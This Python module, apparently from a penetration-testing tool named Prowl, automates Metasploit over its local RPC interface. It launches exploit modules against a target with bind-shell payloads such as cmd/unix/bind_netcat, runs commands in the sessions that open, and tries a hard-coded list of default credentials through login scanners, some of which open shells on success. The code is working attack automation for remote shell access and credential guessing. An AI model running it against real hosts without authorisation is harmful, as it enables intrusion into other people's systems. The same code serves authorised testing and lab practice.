"""Local Metasploit RPC client.

Metasploit runs inside this same container as `msfrpcd` bound to localhost. The
engine talks to it over a tiny msgpack-RPC client, so an exploit session stays
alive between requests: that is what lets Prowl open a real interactive shell in
the interface instead of firing a one-shot command that dies immediately.
"""
from __future__ import annotations

import os
import re
import time
import urllib.request
import urllib.error

try:
    import msgpack
except ImportError:  # installed from requirements (msgpack)
    msgpack = None

HOST = os.environ.get("MSF_RPC_HOST", "127.0.0.1")
PORT = int(os.environ.get("MSF_RPC_PORT", "55553"))
USER = os.environ.get("MSF_RPC_USER", "msf")
PASS = os.environ.get("MSF_RPC_PASS", "")

_token = None


def _norm(obj):
    """msfrpcd packs strings as msgpack raw, handed back as bytes; decode to str."""
    if isinstance(obj, bytes):
        try:
            return obj.decode("utf-8")
        except UnicodeDecodeError:
            return obj
    if isinstance(obj, dict):
        return {_norm(k): _norm(v) for k, v in obj.items()}
    if isinstance(obj, list):
        return [_norm(v) for v in obj]
    return obj


def _rpc(method, *args, token=None, timeout=20):
    """One msgpack-RPC call to the local msfrpcd (SSL off). Returns the decoded reply."""
    if msgpack is None:
        raise RuntimeError("msgpack not installed")
    payload = [method]
    if token is not None:
        payload.append(token)
    payload.extend(args)
    body = msgpack.packb(payload, use_bin_type=False)
    req = urllib.request.Request(
        f"http://{HOST}:{PORT}/api/", data=body,
        headers={"Content-Type": "binary/message-pack"},
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return _norm(msgpack.unpackb(r.read(), raw=False, strict_map_key=False))
    except urllib.error.HTTPError as e:
        try:
            data = _norm(msgpack.unpackb(e.read(), raw=False, strict_map_key=False))
        except Exception:
            raise
        if isinstance(data, dict):
            m = data.get("error_message") or data.get("error_string") or data.get("message")
            if m:
                raise RuntimeError(str(m))
        raise


def _login(force=False):
    """Log in and cache the token. msfrpcd can take a while to come up after the
    container starts, so the caller handles 'not ready yet' by retrying later."""
    global _token
    if _token and not force:
        return _token
    if not PASS:
        raise RuntimeError("MSF_RPC_PASS is not set")
    res = _rpc("auth.login", USER, PASS)
    if not isinstance(res, dict) or res.get("result") != "success":
        raise RuntimeError("Metasploit RPC authentication refused")
    _token = res["token"]
    return _token


def available():
    """True when the local Metasploit RPC answers and accepts our login. False while
    msfrpcd is still booting or absent, so the UI can say 'starting up, try again'."""
    if msgpack is None or not PASS:
        return False
    try:
        _login()
        return True
    except Exception:
        # token may have expired; try once more fresh
        try:
            _login(force=True)
            return True
        except Exception:
            return False


def _call(method, *args, **kw):
    """RPC call with the auth token, re-logging in once if the token expired."""
    tok = _login()
    try:
        return _rpc(method, *args, token=tok, **kw)
    except RuntimeError as e:
        if "token" in str(e).lower() or "authenticate" in str(e).lower():
            tok = _login(force=True)
            return _rpc(method, *args, token=tok, **kw)
        raise


# Reliable, architecture-independent bind command shells, best first. A bind payload
# opens the shell on the target and Prowl connects in, so nothing has to call back to the
# NATed container. The module's own default is often a reverse payload that needs an
# LHOST Prowl cannot provide, which is why an explicit bind payload is chosen.
_BIND_PREFERENCE = [
    "cmd/unix/bind_netcat",
    "cmd/unix/bind_perl",
    "cmd/unix/bind_ruby",
    "cmd/unix/bind_awk",
    "cmd/unix/bind_python",
    "generic/shell_bind_tcp",
]


def bind_payload_for(fullname):
    """Pick a bind payload the module supports. Returns a payload refname, or None to let
    the module use its own default."""
    mtype, _, refname = fullname.partition("/")
    try:
        res = _call("module.compatible_payloads", mtype, refname)
    except Exception:
        return None
    payloads = []
    if isinstance(res, dict):
        payloads = res.get("payloads") or res.get("result") or []
    payloads = [p.replace("payload/", "") for p in payloads]
    pset = set(payloads)
    # 1. A preferred reliable unix bind command shell, in order.
    for pref in _BIND_PREFERENCE:
        if pref in pset:
            return pref
    # 2. Any architecture-independent unix bind command shell.
    for p in payloads:
        if p.startswith("cmd/unix/bind_"):
            return p
    # 3. A generic bind shell.
    for p in payloads:
        if "bind" in p and p.startswith("generic/"):
            return p
    # 4. Any bind payload at all (last resort; may be architecture-specific).
    for p in payloads:
        if "bind" in p:
            return p
    return None


def run_exploit(fullname, rhost, rport="", payload=None, lport=4444, wait=45):
    """Run an exploit module against the target over RPC and watch for a new session.
    Returns {opened, session_id, session_type, output}. Forces a bind payload so nothing
    has to connect back to the NATed container, and records a short diagnostic in output
    (payload used, job id, outcome) so a failure explains itself."""
    mtype, _, refname = fullname.partition("/")
    if not mtype or not refname:
        return {"opened": False, "output": "Bad module name."}
    opts = {"RHOSTS": str(rhost)}
    if rport:
        opts["RPORT"] = str(rport)
    if payload is None:
        payload = bind_payload_for(fullname)
    # The compatible-payload lookup can fail or come back empty over RPC; for a unix or
    # multi command exploit a universal unix bind command shell is the right choice and
    # needs no LHOST, so force it rather than fall back to the module's reverse default.
    if not payload and (fullname.startswith("exploit/unix/")
                        or fullname.startswith("exploit/multi/")):
        payload = "cmd/unix/bind_netcat"
    diag = [f"payload={payload or 'module default'}"]
    if payload:
        opts["PAYLOAD"] = payload
        opts["LPORT"] = str(lport)
    try:
        before = set((_call("session.list") or {}).keys())
    except Exception:
        before = set()
    try:
        res = _call("module.execute", mtype, refname, opts)
    except Exception as e:
        return {"opened": False, "output": "; ".join(diag) + f"; execute error: {e}"}
    if isinstance(res, dict) and res.get("error"):
        detail = res.get("error_message") or res.get("error_string") or "module error"
        return {"opened": False, "output": "; ".join(diag) + f"; {detail}"}
    job_id = res.get("job_id") if isinstance(res, dict) else None
    diag.append(f"job={job_id}")
    end = time.time() + wait
    while time.time() < end:
        time.sleep(2)
        try:
            cur = _call("session.list") or {}
        except Exception:
            continue
        new = set(cur.keys()) - before
        if new:
            sid = sorted(new, key=lambda x: str(x))[0]
            s = cur.get(sid, {}) if isinstance(cur, dict) else {}
            return {"opened": True, "session_id": str(sid),
                    "session_type": s.get("type", ""),
                    "output": "; ".join(diag) + f"; session {sid} opened via {fullname}"}
    return {"opened": False, "job_id": job_id,
            "output": "; ".join(diag) + f"; no session within {wait}s"}


def _read_once(real_key, meterpreter):
    try:
        if meterpreter:
            out = _call("session.meterpreter_read", real_key)
        else:
            out = _call("session.shell_read", real_key)
    except Exception:
        return ""
    return out.get("data", "") if isinstance(out, dict) else ""


def session_run(sid, cmd, wait=6.0):
    """Run one command inside an open session and return its output. Writes the command,
    then reads in a loop until output arrives, because a network command shell takes a
    moment to answer and a single early read comes back empty. Works for command-shell
    and meterpreter sessions."""
    try:
        lst = _call("session.list") or {}
    except Exception as e:
        return {"ok": False, "error": str(e)}
    real_key, meta = None, {}
    if isinstance(lst, dict):
        for k, v in lst.items():
            if str(k) == str(sid):
                real_key, meta = k, (v if isinstance(v, dict) else {})
                break
    if real_key is None:
        return {"ok": False, "error": "Session closed."}
    meterpreter = (meta.get("type") or "").lower() == "meterpreter"
    try:
        if meterpreter:
            _call("session.meterpreter_run_single", real_key, cmd)
        else:
            _read_once(real_key, False)  # flush anything pending (prompt, banner)
            _call("session.shell_write", real_key, cmd + "\n")
    except Exception as e:
        return {"ok": False, "error": str(e)}
    # Poll for output: collect what comes, and stop once it has arrived and gone quiet.
    buf = ""
    end = time.time() + wait
    while time.time() < end:
        time.sleep(0.5)
        chunk = _read_once(real_key, meterpreter)
        if chunk:
            buf += chunk
        elif buf:
            break
    return {"ok": True, "output": buf}


def session_kill(sid):
    try:
        _call("session.stop", str(sid))
        return True
    except Exception:
        return False


# ---- weak-credential testing (login scanners) ----
# A small, curated list of common weak and default credentials, "user password" per line.
# Kept short on purpose: this step is loud, so it tries a handful of well-known defaults
# rather than a full brute force. BLANK_PASSWORDS also tries each user with no password.
WEAK_CREDENTIALS = [
    "msfadmin msfadmin",
    "user user",
    "root root",
    "root toor",
    "root password",
    "root msfadmin",
    "admin admin",
    "admin password",
    "postgres postgres",
    "service service",
    "tomcat tomcat",
    "guest guest",
    "sys batch",
    "klog 123456789",
    "mysql mysql",
]

_CREDS_PATH = "/tmp/prowl_userpass.txt"
_SUCCESS_RE = re.compile(r"[Ss]uccess(?:ful)?:?\s*'?([^'\s]+):([^'\s]*)'?")


def _console_run(commands, wait=90):
    """Run a block of console commands in a fresh Metasploit console over RPC and return
    the full text output. Used for modules whose results are printed rather than returned
    as a session (the login scanners)."""
    cid = None
    try:
        created = _call("console.create")
        cid = created.get("id") if isinstance(created, dict) else None
        if cid is None:
            return ""
        _call("console.write", cid, commands if commands.endswith("\n") else commands + "\n")
        out, idle = "", 0
        end = time.time() + wait
        while time.time() < end:
            time.sleep(1.0)
            r = _call("console.read", cid)
            data = r.get("data", "") if isinstance(r, dict) else ""
            busy = r.get("busy", False) if isinstance(r, dict) else False
            if data:
                out += data
                idle = 0
            else:
                idle += 1
            # Finished once the console is idle and has gone quiet for a couple of reads.
            if not busy and idle >= 2:
                break
        return out
    except Exception as e:
        return f"[console error: {e}]"
    finally:
        if cid is not None:
            try:
                _call("console.destroy", cid)
            except Exception:
                pass


def run_login(module, rhost, rport="", wait=90):
    """Run a Metasploit login scanner against the target with the built-in weak-credential
    list and report any valid credentials found. Some scanners (SSH, Telnet) also open a
    session on success; that session id is returned so the interface can open a shell on it.
    Returns {creds: [[user, pass], ...], session_id, session_type, output}."""
    mtype, _, refname = module.partition("/")
    if not mtype or not refname:
        return {"creds": [], "output": "Bad module name."}
    try:
        with open(_CREDS_PATH, "w", encoding="utf-8") as f:
            f.write("\n".join(WEAK_CREDENTIALS) + "\n")
    except Exception as e:
        return {"creds": [], "output": f"Could not write credential list: {e}"}
    try:
        before = set((_call("session.list") or {}).keys())
    except Exception:
        before = set()
    cmds = [f"use {module}", f"set RHOSTS {rhost}"]
    if rport:
        cmds.append(f"set RPORT {rport}")
    cmds += [
        f"set USERPASS_FILE {_CREDS_PATH}",
        "set BLANK_PASSWORDS true",
        "set USER_AS_PASS true",
        "set STOP_ON_SUCCESS false",
        "set VERBOSE false",
        "set CreateSession true",
        "run",
    ]
    out = _console_run("\n".join(cmds), wait=wait)
    creds = []
    for line in out.splitlines():
        if "success" not in line.lower():
            continue
        m = _SUCCESS_RE.search(line)
        if m:
            pair = [m.group(1), m.group(2)]
            if pair not in creds:
                creds.append(pair)
    session_id, session_type = None, ""
    try:
        cur = _call("session.list") or {}
        new = set(cur.keys()) - before
        if new:
            sid = sorted(new, key=lambda x: str(x))[0]
            s = cur.get(sid, {}) if isinstance(cur, dict) else {}
            session_id, session_type = str(sid), s.get("type", "")
    except Exception:
        pass
    return {"creds": creds, "session_id": session_id,
            "session_type": session_type, "output": out}
